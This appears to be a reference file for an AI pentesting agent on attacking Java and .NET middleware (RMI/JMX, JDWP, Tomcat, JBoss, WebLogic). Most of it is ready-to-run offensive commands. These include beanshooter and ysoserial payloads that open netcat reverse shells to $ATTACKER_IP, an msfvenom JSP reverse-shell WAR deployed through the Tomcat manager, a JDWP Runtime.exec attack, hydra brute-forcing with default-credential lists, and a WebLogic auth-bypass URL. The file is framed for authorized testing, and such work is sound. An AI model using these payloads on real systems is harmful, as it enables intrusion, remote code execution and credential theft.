
# Internal Middleware — Java/.NET App Servers, RMI/JMX & Deserialization

Scope/ROE and severity caveats: see `internal-methodology`. File-specific:
deserialization payloads, WAR/JSP webshell deployment, and JDWP attach all achieve
code execution and leave artifacts.

**Family boundary**: a deserialization class in a web request handler (not a
directly-exposed service/RMI registry) is `web-injection-deserialization` territory
(JNDI/Log4Shell → `web-injection-other`). Once code exec lands →
`skill_ref('windows-host-methodology', 'windows-privesc')`/`skill_ref('linux-host-methodology', 'linux-privesc')` or `references/pivot-ligolo-chisel.md`.

## Java RMI/JMX

```bash
nmap -sV --script "rmi-dumpregistry or rmi-vuln-classloader" -p $PORT $TARGET
```

`rmg` (remote-method-guesser) and `beanshooter` are operator-provisioned
(`command -v rmg`, `command -v beanshooter`); when absent, hand back the exact
prerequisite and use the nmap NSE results plus manual RMI work rather than
installing them. Exploitation needs an approved default-credential or no-auth
endpoint first:

```bash
rmg scan $TARGET --ports 0-65535              # remote-method-guesser: full RMI service scan
rmg enum $TARGET $PORT                         # enumerate bound names/classes
```

**Exploitation** — a poorly-configured RMI/JMX endpoint (no auth, or
default credentials) allows loading arbitrary MBeans or deserialization
attacks directly:

```bash
beanshooter info $TARGET $PORT                # list attributes
beanshooter brute $TARGET $PORT                # brute a password-protected JMX endpoint
# $LISTENER_PORT: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
beanshooter standard $TARGET $PORT exec 'nc $ATTACKER_IP $LISTENER_PORT -e ash'
beanshooter serial $TARGET $PORT CommonsCollections6 "nc $ATTACKER_IP $LISTENER_PORT -e ash" --username admin --password admin
```
`sjet`/`mjet` (Jython-based) offer an alternative install/command/shell
workflow when the target can reach an attacker-hosted HTTP server for
MLet/JAR staging. Metasploit's `exploit/multi/misc/java_rmi_server` covers
the common default-configuration RCE case directly.

## Java & .NET Insecure Deserialization

**Detection** (byte/string signatures in observed traffic or stored data):

| Signature | Indicates |
|---|---|
| `AC ED 00 05` (hex) / `rO0` (base64) | Java serialized object |
| `Content-Type: application/x-java-serialized-object` | Java serialization over HTTP |
| `AAEAAD` (hex) | .NET `BinaryFormatter` |
| `FF01` (hex) / `/w` (base64) | .NET ViewState |

The full cross-language fingerprint matrix (adding PHP/pickle/Ruby and
gzip-wrapped Java) is in the `web-injection-deserialization` spine:
`skill_load('web-injection-deserialization')`.

**Java — ysoserial** — full chain selection and blind-classpath enumeration:
`skill_ref('web-injection-deserialization', 'java')`. Network-delivery usage:

```bash
# ysoserial is a zsh alias: the exec/job-safe invocation (Java 17's TemplatesImpl
# chains need the --add-opens flags it carries — see `references/exec-safe-tools.md`)
/usr/lib/jvm/java-11-openjdk/bin/java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar /opt/tools/ysoserial/ysoserial.jar CommonsCollections1 'calc.exe' > payload.bin
/usr/lib/jvm/java-11-openjdk/bin/java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar /opt/tools/ysoserial/ysoserial.jar CommonsCollections6 "nc $ATTACKER_IP $LISTENER_PORT -e ash" > payload.bin
```
Gadget chain choice must match the target's classpath (Commons-Collections/Spring/Groovy
families cover the most frequently-present dependencies); use a `URLDNS` no-RCE DNS canary
first to confirm the sink deserializes your stream before any command-execution chain.

**.NET — ysoserial.net / ysonet**:

```powershell
ysoserial.exe -f BinaryFormatter -g PSObject -o base64 -c "calc" -t
ysoserial.exe -f Json.Net -g ObjectDataProvider -o raw -c "calc" -t
```
Gadget (`-g`) depends on formatter (`-f`) — `ObjectDataProvider` pairs with
`Json.Net`/`XamlReader`-based formatters, `PSObject`/`WindowsIdentity`
gadgets target `BinaryFormatter`.

**JSON library deserialization** (Jackson, common in Java middleware) —
polymorphic type handling (`@class`/type-hint fields) lets an attacker
specify an arbitrary class to instantiate. The gadget catalogue (JDBC-driver
chains, TemplatesImpl, Spring context), the `MismatchedInputException`
confirmation oracle, and the FastJSON/XStream variants are owned by
`web-injection-deserialization`:
`skill_ref('web-injection-deserialization', 'java')` (its Jackson section) —
the payloads are delivery-agnostic.

**JSF ViewState** (Java middleware using JavaServer Faces — Mojarra or
MyFaces): the ViewState parameter is itself often a serialized Java object
(`rO0`/`H4sIAAA` prefixes). MAC/encryption check, weak-default-secret brute
(`jexboss`/`InYourFace`), and forgeable-ViewState payload assembly:
`skill_ref('web-injection-deserialization', 'java')` (its JSF ViewState
section).

## JDWP (Java Debug Wire Protocol)

An exposed JDWP port is unauthenticated RCE by design — attach a debugger and invoke `java.lang.Runtime.exec()` in the target JVM. It surfaces on app servers started with `-agentlib:jdwp=transport=dt_socket,server=y,suspend=n`.

```bash
nmap -sV -p8000,8787,5005,8453 $TARGET                 # -sV identifies the JDWP handshake (no dedicated NSE script)
(printf 'JDWP-Handshake'; sleep 1) | nc $TARGET 8000   # handshake fingerprint by hand
python2 /opt/tools/jdwp-shellifier/jdwp-shellifier.py -t $TARGET -p 8000 --cmd 'id'   # attach → Runtime.exec
```
Common ports: 8000, 8787, 5005, 8453.

## Java Application Servers

Fingerprint first (error pages, `Server:`/`X-Powered-By`, default ports, favicon hash).

### Tomcat (8080/8443, 8005 shutdown)

`/manager/html` (GUI) and `/manager/text` / `/host-manager/html`, gated by `conf/tomcat-users.xml` roles (`manager-gui`, `manager-script`). Default/weak creds: `tomcat:tomcat`, `admin:admin`, `tomcat:s3cret`.

```bash
nmap -p8080 --script http-default-accounts --script-args http-default-accounts.name=tomcat $TARGET   # logs in with default pairs: check the lockout policy first
hydra -C /opt/lists/seclists/Passwords/Default-Credentials/tomcat-betterdefaultpasslist.txt -s 8080 $TARGET http-get /manager/html
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=$LISTENER_PORT -f war -o shell.war    # exec-safe form: `references/exec-safe-tools.md`
# catch on your booked port per skill_ref('internal-methodology', 'c2-shells'); then:
curl -u tomcat:tomcat -T shell.war "http://$TARGET:8080/manager/text/deploy?path=/shell"
```
Version add-ons: CVE-2017-12617 (PUT JSP upload, readonly=false), CVE-2020-1938
(Ghostcat — AJP 8009 file read/include → RCE), session-deserialization CVEs.

### JBoss / WildFly (8080, 9990 mgmt, 1099 RMI, 4444/4446 invoker)

Legacy JBoss AS exposes jmx-console/web-console (often no auth), the `DeploymentFileRepository` MBean (write a WAR), and the HTTP/JMX Invoker (unauth deserialization). `JexBoss` automates all of it — operator-provisioned (`command -v jexboss`); when absent, hand back the prerequisite and drive the same paths by hand:

```bash
curl "http://$TARGET:8080/jmx-console/HtmlAdaptor"     # DeploymentFileRepository.store() → drop .war/.jsp
```

With `jexboss` provisioned:

```bash
jexboss -host http://$TARGET:8080
```
Modern WildFly locks these down — target the `9990` management interface with
weak `add-user.sh` accounts → deploy via the mgmt API/CLI.

### WebLogic (7001)

Two paths: the **T3/IIOP deserialization** family (default protocol on 7001 —
CVE-2015-4852, CVE-2017-3248/CVE-2018-2628 JRMP, CVE-2019-2725,
CVE-2020-2555/2883) and the **console auth bypass** CVE-2020-14882 (+ -14883)
reaching authenticated RCE unauthenticated.

```bash
python3 weblogicScan.py -u $TARGET -p 7001            # operator-provisioned (hand back if absent) — version + CVE sweep
curl "http://$TARGET:7001/console/css/%252e%252e%252fconsole.portal"  # 14882 bypass
# T3 deser: appropriate ysoserial/JRMP gadget for the version
```

### WebSphere / GlassFish

**WebSphere** — SOAP-connector and JMX deserialization (CVE-2015-7450 Commons
Collections), admin console (9060/9043) with default creds. **GlassFish** —
admin console 4848 (default `admin` / blank or `adminadmin`), authenticated WAR
deploy for RCE; CVE-2017-1000028 path-traversal file read on older builds.

## Next steps

Code execution here runs as the app-server service account — hand off to
`skill_ref('windows-host-methodology', 'windows-privesc')`/`skill_ref('linux-host-methodology', 'linux-privesc')` for local escalation, or
`references/pivot-ligolo-chisel.md` to pivot. Service-account creds and connection
strings recovered from config files feed the `references/databases-*` references and, in a domain
context, `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`). See `internal-methodology` for sequencing.
